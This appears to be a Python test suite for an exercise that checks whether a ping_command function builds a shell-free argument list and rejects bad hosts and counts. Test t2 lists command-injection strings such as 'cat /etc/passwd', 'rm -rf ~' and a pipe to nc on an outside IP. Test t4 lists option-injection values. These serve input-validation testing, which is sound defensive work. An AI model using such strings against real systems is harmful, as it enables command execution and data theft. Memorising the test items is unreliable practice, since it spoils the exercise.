def _raises(host, count="4"):
    try:
        got = ping_command(host, count)
    except ValueError:
        return True
    return got

def t1():
    got = ping_command("lab-pc-12.cse.example")
    assert got == ["ping", "-c", "4", "lab-pc-12.cse.example"], (
        f"expected an argument list for subprocess.run without a shell: ['ping', '-c', '4', host]. Got {got!r}")
    got = ping_command("10.10.4.21", "2")
    assert got == ["ping", "-c", "2", "10.10.4.21"], f"got {got!r}"
__t("Normal hosts become a plain argument list", t1)

def t2():
    for host in ("8.8.8.8; cat /etc/passwd", "8.8.8.8 && rm -rf ~", "8.8.8.8 | nc 198.51.100.9 4444",
                 "$(reboot)", "`id`", "lab-pc-12\nwhoami"):
        got = _raises(host)
        assert got is True, f"host {host!r} contains shell syntax; it must raise ValueError, got {got!r}"
__t("Shell metacharacters in the host are refused", t2)

def t3():
    for count in ("4; id", "-1", "0", "11", "1e3", "four", "", " 4"):
        got = _raises("10.10.4.21", count)
        assert got is True, f"count {count!r} is not a whole number from 1 to 10; raise ValueError, got {got!r}"
    assert ping_command("10.10.4.21", 10)[2] == "10", "an int count of 10 is fine and goes in as the string '10'"
__t("Count must be a number from 1 to 10", t3)

def t4():
    for host in ("-f", "-c1000000", "--help", "-oProxyCommand=id"):
        got = _raises(host)
        assert got is True, (
            f"{host!r} has no shell syntax but ping would read it as an option (argument injection). "
            f"Host names never start with '-'. Got {got!r}")
__t("Option injection: a host that starts with a dash", t4, True)

def t5():
    for host in ("::1", "2001:db8::42", "LAB-PC-12.CSE.EXAMPLE", "router.", "a" * 63 + ".example"):
        got = ping_command(host)
        assert got == ["ping", "-c", "4", host], f"{host!r} is a valid address or name, expected it unchanged. Got {got!r}"
__t("IPv6, upper case, trailing dot and 63-character labels are fine", t5, True)

def t6():
    for host in ("", ".", "a..b", "a" * 64 + ".example", ("abc." * 64) + "in", "under_score.example",
                 "lab pc", "lab-.example", None, 1234, "１２３.example"):
        got = _raises(host)
        assert got is True, f"{host!r} is not a valid host name; raise ValueError, got {got!r}"
__t("Empty, malformed and over-long names", t6, True)
